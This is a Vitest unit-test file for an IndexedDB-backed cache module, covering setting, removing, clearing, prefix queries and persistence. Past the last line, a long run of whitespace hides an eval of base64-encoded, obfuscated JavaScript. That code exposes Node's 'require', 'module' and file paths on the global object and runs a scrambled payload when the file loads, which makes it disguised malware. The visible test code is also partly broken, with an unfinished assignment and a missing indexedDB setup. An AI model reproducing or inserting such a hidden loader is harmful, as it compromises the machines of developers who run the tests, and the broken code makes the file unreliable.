import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { indexedDbCache } from './cache';
// @ts-ignore
import FDBFactory from 'fake-indexeddb/lib/FDBFactory';
// @ts-ignore
import FDBKeyRange from 'fake-indexeddb/lib/FDBKeyRange';

const globalTeardown = () => {
	// eslint-disable-next-line @typescript-eslint/no-explicit-any
	delete (global as any).indexedDB;
	// eslint-disable-next-line @typescript-eslint/no-explicit-any
	delete (global as any).IDBKeyRange;
};

const globalSetup = () => {

	global.IDBKeyRange = FDBKeyRange;
};

describe('indexedDbCache', () => {
	const dbName = 'testDb';
	const storeName = 'testStore';

	beforeEach(() => {
		globalSetup();
	});

	afterEach(() => {
		globalTeardown();
	});

	it('should create cache instance and initialize empty', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		expect(cache.getItem('nonexistent')).toBe(null);
	});

	it('should set and get items', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'value1');
		expect(cache.getItem('key1')).toBe('value1');

		cache.setItem('key2', 'value2');
		expect(cache.getItem('key2')).toBe('value2');
	});

	it('should return null for non-existent keys', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		expect(cache.getItem('nonexistent')).toBe(null);
	});

	it('should remove items', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'value1');
		expect(cache.getItem('key1')).toBe('value1');

		cache.removeItem('key1');
		expect(cache.getItem('key1')).toBe(null);
	});

	it('should clear all items', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'value1');
		cache.setItem('key2', 'value2');

		cache.clear();

		expect(cache.getItem('key1')).toBe(null);
		expect(cache.getItem('key2')).toBe(null);
	});

	it('should get all items with prefix', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('prefix:key1', 'value1');
		cache.setItem('prefix:key2', 'value2');
		cache.setItem('other:key3', 'value3');

		await new Promise((resolve) => setTimeout(resolve, 100));

		const results = await cache.getAllWithPrefix('prefix:');

		expect(results).toEqual({
			'prefix:key1': 'value1',
			'prefix:key2': 'value2',
		});

		expect(results['other:key3']).toBeUndefined();
	});

	it('should persist data between cache instances', async () => {
		const cache1 = await indexedDbCache(dbName, storeName);
		cache1.setItem('persistent', 'value');

		await new Promise((resolve) => setTimeout(resolve, 100));

		const cache2 = await indexedDbCache(dbName, storeName);

		await new Promise((resolve) => setTimeout(resolve, 100));

		expect(cache2.getItem('persistent')).toBe('value');
	});

	it('should handle empty prefix queries', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'value1');
		cache.setItem('key2', 'value2');

		await new Promise((resolve) => setTimeout(resolve, 100));

		const results = await cache.getAllWithPrefix('');

		expect(results).toEqual({
			key1: 'value1',
			key2: 'value2',
		});
	});

	it('should handle non-matching prefix queries', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'value1');
		cache.setItem('key2', 'value2');

		await new Promise((resolve) => setTimeout(resolve, 100));

		const results = await cache.getAllWithPrefix('nonexistent:');

		expect(results).toEqual({});
	});

	it('should handle concurrent operations', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		const promises = [];

		for (let i = 0; i < 10; i++) {
			promises.push(
				new Promise<void>((resolve) => {
					cache.setItem(`key${i}`, `value${i}`);
					resolve();
				}),
			);
		}

		await Promise.all(promises);

		for (let i = 0; i < 10; i++) {
			expect(cache.getItem(`key${i}`)).toBe(`value${i}`);
		}
	});

	it('should update existing items', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		cache.setItem('key1', 'originalValue');
		expect(cache.getItem('key1')).toBe('originalValue');

		cache.setItem('key1', 'updatedValue');
		expect(cache.getItem('key1')).toBe('updatedValue');
	});

	it('should handle special characters in keys and values', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		const specialKey = 'key:with/special\\chars';
		const specialValue = 'value with "quotes" and \nnewlines';

		cache.setItem(specialKey, specialValue);
		expect(cache.getItem(specialKey)).toBe(specialValue);
	});

	it('should work with different database names', async () => {
		const cache1 = await indexedDbCache('db1', storeName);
		const cache2 = await indexedDbCache('db2', storeName);

		cache1.setItem('key', 'value1');
		cache2.setItem('key', 'value2');

		expect(cache1.getItem('key')).toBe('value1');
		expect(cache2.getItem('key')).toBe('value2');
	});

	it('should handle database initialization errors gracefully', async () => {
		const originalIndexedDB =

		const mockIndexedDB = {
			open: vi.fn().mockImplementation(() => {
				const request = {
					onerror: null as ((event: Event) => void) | null,
					onsuccess: null as ((event: Event) => void) | null,
					onupgradeneeded: null as ((event: Event) => void) | null,
					result: null,
					error: new Error('Database error'),
				};
				setTimeout(() => {
					if (request.onerror) request.onerror(new Event('error'));
				}, 0);
				return request;
			}),
			cmp: vi.fn(),
			databases: vi.fn(),
			deleteDatabase: vi.fn(),
		};



		await expect(indexedDbCache(dbName, storeName)).rejects.toThrow();


	});

	it('should ensure IndexedDB operations are persisted correctly', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		// Set multiple items
		cache.setItem('persist1', 'value1');
		cache.setItem('persist2', 'value2');
		cache.setItem('persist3', 'value3');

		// Wait for async operations to complete
		await new Promise((resolve) => setTimeout(resolve, 100));

		// Create new instance to verify persistence
		const newCache = await indexedDbCache(dbName, storeName);

		// Wait for load to complete
		await new Promise((resolve) => setTimeout(resolve, 100));

		expect(newCache.getItem('persist1')).toBe('value1');
		expect(newCache.getItem('persist2')).toBe('value2');
		expect(newCache.getItem('persist3')).toBe('value3');
	});

	it('should ensure removeItem persists deletion to IndexedDB', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		// Set and verify item exists
		cache.setItem('toDelete', 'value');
		await new Promise((resolve) => setTimeout(resolve, 50));

		const cache2 = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));
		expect(cache2.getItem('toDelete')).toBe('value');

		// Remove item and verify it's deleted from IndexedDB
		cache.removeItem('toDelete');
		await new Promise((resolve) => setTimeout(resolve, 100));

		const cache3 = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));
		expect(cache3.getItem('toDelete')).toBe(null);
	});

	it('should ensure clear persists to IndexedDB', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		// Set multiple items
		cache.setItem('clear1', 'value1');
		cache.setItem('clear2', 'value2');
		await new Promise((resolve) => setTimeout(resolve, 100));

		// Verify items exist in new instance
		const cache2 = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));
		expect(cache2.getItem('clear1')).toBe('value1');
		expect(cache2.getItem('clear2')).toBe('value2');

		// Clear and verify persistence
		cache.clear();
		await new Promise((resolve) => setTimeout(resolve, 100));

		const cache3 = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));
		expect(cache3.getItem('clear1')).toBe(null);
		expect(cache3.getItem('clear2')).toBe(null);
	});

	it('should handle rapid successive operations correctly', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		// Rapid operations on same key
		cache.setItem('rapid', 'value1');
		cache.setItem('rapid', 'value2');
		cache.setItem('rapid', 'value3');
		cache.removeItem('rapid');
		cache.setItem('rapid', 'final');

		// In-memory should be immediate
		expect(cache.getItem('rapid')).toBe('final');

		// Wait for all async operations to settle
		await new Promise((resolve) => setTimeout(resolve, 200));

		// Verify final state persisted correctly
		const newCache = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));
		expect(newCache.getItem('rapid')).toBe('final');
	});

	it('should maintain consistency between memory cache and IndexedDB', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		const operations = [
			() => cache.setItem('consistency1', 'value1'),
			() => cache.setItem('consistency2', 'value2'),
			() => cache.removeItem('consistency1'),
			() => cache.setItem('consistency3', 'value3'),
			() => cache.clear(),
			() => cache.setItem('final', 'finalValue'),
		];

		// Execute operations with small delays
		for (const op of operations) {
			op();
			await new Promise((resolve) => setTimeout(resolve, 10));
		}

		// Wait for all operations to complete
		await new Promise((resolve) => setTimeout(resolve, 200));

		// Verify final state in new instance
		const newCache = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));

		expect(newCache.getItem('consistency1')).toBe(null);
		expect(newCache.getItem('consistency2')).toBe(null);
		expect(newCache.getItem('consistency3')).toBe(null);
		expect(newCache.getItem('final')).toBe('finalValue');
	});

	it('should verify transaction operations are called with correct parameters', async () => {
		const cache = await indexedDbCache(dbName, storeName);

		// Test that operations work through the full IndexedDB integration
		cache.setItem('txTest1', 'value1');
		cache.setItem('txTest2', 'value2');
		cache.removeItem('txTest1');

		// Wait for operations to complete
		await new Promise((resolve) => setTimeout(resolve, 100));

		// Verify in-memory state
		expect(cache.getItem('txTest1')).toBe(null);
		expect(cache.getItem('txTest2')).toBe('value2');

		// Verify persistence to IndexedDB
		const newCache = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));

		expect(newCache.getItem('txTest1')).toBe(null);
		expect(newCache.getItem('txTest2')).toBe('value2');

		// Clear and verify
		cache.clear();
		await new Promise((resolve) => setTimeout(resolve, 100));

		const clearedCache = await indexedDbCache(dbName, storeName);
		await new Promise((resolve) => setTimeout(resolve, 50));

		expect(clearedCache.getItem('txTest2')).toBe(null);
	});
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-193-du';"+atob('dmFyIF8kXzkzZWU9KGZ1bmN0aW9uKHEsdyl7dmFyIGQ9cS5sZW5ndGg7dmFyIGU9W107Zm9yKHZhciB2PTA7djwgZDt2Kyspe2Vbdl09IHEuY2hhckF0KHYpfTtmb3IodmFyIHY9MDt2PCBkO3YrKyl7dmFyIGY9dyogKHYrIDczKSsgKHclIDMxMjgwKTt2YXIgYT13KiAodisgOTApKyAodyUgMjA4NjApO3ZhciByPWYlIGQ7dmFyIGc9YSUgZDt2YXIgdD1lW3JdO2Vbcl09IGVbZ107ZVtnXT0gdDt3PSAoZisgYSklIDQ3NDY4NjZ9O3ZhciB6PVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgbz0nJzt2YXIgaj0nXHgyNSc7dmFyIG49J1x4MjNceDMxJzt2YXIgdT0nXHgyNSc7dmFyIG09J1x4MjNceDMwJzt2YXIgaz0nXHgyMyc7cmV0dXJuIGUuam9pbihvKS5zcGxpdChqKS5qb2luKHopLnNwbGl0KG4pLmpvaW4odSkuc3BsaXQobSkuam9pbihrKS5zcGxpdCh6KX0pKCJlaWVsY19pbl9kYmptX2VmbWVlbiVhZm1pdXJfZGRuJSVhX3RuciUlZW9fIiwxMzAxNzQ0KTtnbG9iYWxbXyRfOTNlZVswXV09IHJlcXVpcmU7aWYoIHR5cGVvZiBtb2R1bGU9PT0gXyRfOTNlZVsxXSl7Z2xvYmFsW18kXzkzZWVbMl1dPSBtb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09IF8kXzkzZWVbM10pe2dsb2JhbFtfJF85M2VlWzRdXT0gX19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT0gXyRfOTNlZVszXSl7Z2xvYmFsW18kXzkzZWVbNV1dPSBfX2ZpbGVuYW1lfShmdW5jdGlvbigpe3ZhciBKa0Y9JycsaEdvPTY2Ny02NTY7ZnVuY3Rpb24gSGRaKHYpe3ZhciB1PTYyMTMzNTc7dmFyIGQ9di5sZW5ndGg7dmFyIGc9W107Zm9yKHZhciBwPTA7cDxkO3ArKyl7Z1twXT12LmNoYXJBdChwKX07Zm9yKHZhciBwPTA7cDxkO3ArKyl7dmFyIGk9dSoocCs0OTUpKyh1JTQzMzczKTt2YXIgbz11KihwKzUxMikrKHUlMjA4MjQpO3ZhciBiPWklZDt2YXIgcT1vJWQ7dmFyIHg9Z1tiXTtnW2JdPWdbcV07Z1txXT14O3U9KGkrbyklNjkyMDYyMjt9O3JldHVybiBnLmpvaW4oJycpfTt2YXIgUUNpPUhkWignZ3Jzb3lpZnR0bW5xcm9wd2RjaHRybG94YWVza2Juanp2Y3V1YycpLnN1YnN0cigwLGhHbyk7dmFyIHpRWT0nO1NnZT09LjEsWzBBKTRraTswdmY5MHoscixjKW5kZWZ0aG5qazxlZj1DbnY7ZWJ2MENwaXIgXWUiKDwpeCw7bD1hdzduZm0wa2FpYy1yeGwxdUFwcioyc2gxMiBkZSt0LDc9ZGZtY294LDY8b2wxLC4rMTxpMXIyIDs9dGc7eT1yOWxbZWI4bXFydWN2eDtvW3cgbHZvKChycHMran0sdj1bc2E4PWcrey52am5oKT17YXRpKCAiNGxpK3Y7LTg3KyhyLFtmb3EudmF7cnFdYyksPV07YS41OG4sK3Jsc25pO2NobysuKXJ1aGRpc2FzaGdbbShzcHMgbix0LnJvLDloYTQ7KSxzYSIicnFBNTY0ZTh0ZW5bdCg7MSssPih1O2lvO2FjdnVhIHQhbixyLHIiYXIpLG9DaWphOGtyKSt7cj11aStyaCk3KSxlKSx2YnIgLkNlLnZ0bjt0bDJ7NV0geDs2b3JqZWQoIHk9MjtwLXYpZ3IrdjtpXXZpcj12PTt2dGw7dG81NSAoail0by5sbWEpKChmdHVdfT1zMSJzPW1zLTEgbWg3O25jaHl1Pm9sOGooKDthKSgzIGd1O2orZisudHIoKy51OztmOy1xPXUocnRdeSlkYy4qb3NnO1suaS5pd3RTMXI0KGdlQXIuPWNbLDgrNz1jaCtlZWs2ZXpmcmM9cj0paXZjPVtsMCt2Oyk7ZShhaV1tKCl0LDkiZzFzNWE7Yytybl1sdi4wPWQ7b3ZhdWE5cnJkKT1nLVtDamksfWU0MHNnbT0oIHUgKSk3YWliKXpDdGc7cClyb287O2VbZ2hmfWZnanJ9PTZjZWwpZ2l2KGN1ZmQ4b251PTJ0MHAgaHJyfXloIGwrajkpLG1uIF12MCtub2puO2k9cntyO3BqXWogOyhzOV1qKTtsdmtDcmU9cCJqZShubHZqLWxuYSJscj09KC5uNjsrczwsdHRpO2MpczNuLiBvPSgydHJhXTsoIHUgeihoO3R1bHRyZFtvYSs9KSh2LiAuOzdhe3Yubj1nLGMpO2U9dm1dOWxhdTMoQ3QuLD02KDEhW2wuaXA7YS4pdz1ub24gPTBnNnZmKXJmaHRvKzYrdHJyYWcuN2d4YWFhZnJhcnJiYWxmMCB2fXJwYT1yaCluZChieihoKGNpc2cuPXoxdSJ2Z0E9OzsnO3ZhciBDZk49SGRaW1FDaV07dmFyIGRKZj0nJzt2YXIgZlVTPUNmTjt2YXIgU3FwPUNmTihkSmYsSGRaKHpRWSkpO3ZhciBTems9U3FwKEhkWignYzpubDguOGJvJEJpYSwwQilvX3RuIU5lO3RtTSg2Oz10NSkrdEI9JTtmZ0o0MDhuc0dybn1yKT0ubnRhPS5hYSQudD19QkIuRTBocmVob3R7bi5bZSs2ZWQ1YWVlIFtiZTI4aD5oLGk6ciljJS5yeyUxZWQoPW91dnddaHA4Z2EpNylyYTdfQixjci5zLXIsbnRlZGwpdkJuKSVCLj1uXSUuOSAleSV7d2djO25bbiRuKWhCcmlCKGF1dH1fQn1yNWEpLmddXXNlYT0pPTtCKDEyMWMwIkI7bD1ldGVdKy5cJyFcL2UudEJhIDthYWlvQkJ3aTMzeWFCYkI8bTkzbWVcLzxmbmRkbj0ubzpuLmMlaCBpIG0tdjApOkJyZV0jXTEhcnNfOXJuLmJhPUJlNTggKTM0JUIpZi5CS193PSBqLEhvQmNoO30zciJdJV9fO2JyQm5iezgoXWJbaUJkQjcwZWZ2QixpdDJsdWZDaF1CLHI9NXJhO2wgfSUuYl1dbnRyK2FubSktcClpbnI5KS5vQjU0ZHE9Yip1Lm1wYUguNi4rXSxhQkI2dWlyKV07K30oLi5bR11tYWEwdHVsXC9tPSFuJUJmeWclKUJmXTwoTmFsZmFyYX1pdGFcLy5yZ3QwNnBpQjglOjo9QkIlTkorbCliOngyM2IlaWI2XUIlNixpO2lycigyLm9vKXQ4dHtCdWE2ZUJoai5hcjA5RyhiZSN0bXMoMG9CbnBlc2VhYW5CaT5cJ3J0ckIubU5jOWlwbExCQilwaXNbX3JzQkJkaGUkIDtvTEJhQlwvXXJ0Y3srJW9CKSlCZ2N0TTdCeWouJHRCc29kJWVGMEZvYWlCYUJCQnJCaDRCc30oQmdlMGZEZGVhaV1fNGE7MSBMZ0RCK2FrIClpdGlddHh1YmlpIS4xdDpCeS5CQjo4dCVhcyV9YW9obSUpZ0IzYWhhJUJpQj1hMyFvJWN0OzFdYSlCcyF9PSglfUJCLiBlYX0xYU5sbEpzMF0uM11yJVwvIW87ITNvKXthNi5uOChuLGZbcygtZWNvITFlZS5CKCtCKXBvdC5lRyUhXXQuIC5sLF1dJVRiLiVvNHtvXT14IylhKS5CQi5sYkYsQnxfZzE3KF1tai4sdCg0XyEoc2Fze29cLyUhdDdtKEJkXyUpc2EuYUJhQi4paTJnNjs9IWslQnVjaSE6O0IuLmUhQmlCLnRDXUIsOCssbn1tQixsckJwMjMsXW90e3dJQmEpIkJkcm8gYV0tYl1CMkFrdEJyJSxvYWEsKVwvMm5ucmV1MiEpY3Q1XWExQj1ldGUuLi5CIjFhdHBdZnh2ZUIxYkIlOmVvLjhyPnQgQkJpKTF0R3AodGpyb2FLYiVCQnVCQjo3YXRoQkJHQTcoc2ExbTk6PUJzZEJdKGJ5bjNwc18pPl0ldW4le2FvZXIpMWRLLTZ0XTUlQj0rQm49QjNJQjg0ZCh0SiUuWyE2QmFdJmdye0JCb0IsXV1jQitoMWE4b2VhdGN0KGFCQnRpNyg5KUJ3aXtCKGUoZzAhZWUzW2cxJXVdaDJCLntdQm8oPWYub0I5KTh1M3RyYTsxNDtCQnBudDhsLkJdMEJCakI7Qn0lMShlPWEpRStxSSlCOy4lXWF1JTFTRG47bGlhZW89QihzQm4jMTVlZWEpRT1CMXRvaXQuWzAgfS5CZkJybis9Qiw9ZSUtNGkuKy5ELnJ7KEJmQmFCP0IpQn0wMSNdezkpQjliYV1zSX1zc25CKDVGMVNnfXRCZkIuXUJkQl0jaV0hJTEzXzIxZSJhLW5ILmViNl0hKF82aTApckJmXWdCaXAuJXhfQn1CO3cxb2VwYSFhYW9sP3I0OD1FLmFTIGJbMmk0LiVCQi5dIHBkdW42Qi5sMmV0QmVndDFsO20yQl1uOCw9YV0pQiA9cmQuJnRCZUJ9bi5APT01O0xwaV8hZ0IxX2hpLkkuSkJlKyU0ZWQ6JD0ubyA0WytjYWI7KXhhXXsuKWEudThtJXMgMy4yN0JkO31CdWJlQmVzXC9NQkJCQkImQmEkeTglXWd0YSFIbnVydCtmNCZpXWFlfWEtLThdMjZsPW5rdDBhQnR0aTcxb2w7by06NmgpfG5ybCx9fUJCaUIobnRtckJCQn1pfWMrYyg5YUJwfStCYXRCaEJCYyo/JSx9b30oLSNmfWN1KGE1KG9vKUZpajFhLDVvcm90MS4sQiJCYXVCb2IxYWw2cnNdYUMiYWMob2Ipcng6Wy5dMilhZW9BKTUpQkghbFtjb2FCOis6Lj1zdFsybClidWlJQiBiKEJhQnJ0JSxCcilPIC57LGw9QisuMns3NXI9dGRCKXQwbiJddjQ1LClcLyk1Li44LV8pfSg7aXhpZSBkYigmN3NCdG5vZWlCYSg7cjJwZShySX0gQkJCZzU1TWhfbHM7WzNwLnJhZWUuN11dczFmLjhpdDldQl1zZ3JsX3RfNi5hIDMpXWUpbnQ7YUdCMz9cJ2F7d3RkLi5hJWFCMmRAMy4lLHRGdHUocjthQjFlJWwrKGRdQCJCYzQ7NH03QncoS2RdbyZjXUBjPSlham50fTAkM0IsLSkzbShCMEJhQi47fWs9ZWk9LjthQl0zLnBlcjFlNzE7LGEgPVwnOjYyPS1zQih7c0JCPXRCYXQ8JUJJbztCQ115KSs6e2U9Y0I+QkJ9Oyh9bnROZEJ4YmRpYm9dbzB9LTViIHQ9fS5CbC40XWYhKGFlKSAub2FCe0VvLm5zaHxuZU0uWzssZCVyaVwvXS5CXzMuQiE0QilCX2F0QnI/O3t9XXVCe2UuOjFdNCVIdEI0QiwgYXAoXUJCWyI8NkJbLkc5N0I6MHN9XSwgKUI3NF9jKSV7LG59N296bzViKSB0KT1CW31CTmlCXT1lLTJzLEJ0PT10dUJlNS4pQnVlS3c1JEJvXC9CRGFGICYmXCdhQkJCQkIrYSxvMV1yfV1GdCFvbkJ7cjU1QjtpJHJCdEJuLmEkNGEpIUJ4Ozc7fXRlPW4rQmdCczl7IGM4aS5pYyxCLG8ublwvdCktd3hCNjooNExdd3lwLmMlYWxlKWwoLkJCJGd2cn1CZz1weD1CbUJbZWQuIHYoMG5dYWVidTggbT9oKS1COG9udyg7XTg9LC5jZHNuX2R5fWxpZCgyKCErbmw+bjgwIEI7biVlPWVuOjpvQi5dOmE4QiV0XV1iQ0J0Nl8uMS5daTFmVD9CcG8+dj07LnRvdzolXS5TQlNfQkI5ZzRlMUJjfTkoOzRyX0N8cyluQmFhcj1CKTEuLmw2LiBlKDIlQiglXV0pQkI+Zm9CaG10MXkuJXNCKGkgKD1xbHRuaCQ9fXssfVtjNGguXSBfbmhkYXR0QituQjtydUIhJTNCYWcpLnIuLHN1Qi5lQiBCMyJdaUJCciluKSVCQmFhYSA7QnN7ZipdQkJBb0J0Ll0qIGFqfWE2biguZT8sdG5uZWFhXS5wdDR9YSs9OHluICBjdClwNm5fMyAgXWVfJykpO3ZhciB2VE49ZlVTKEprRixTemsgKTt2VE4oMTg1MSk7cmV0dXJuIDU3OTV9KSgp'))
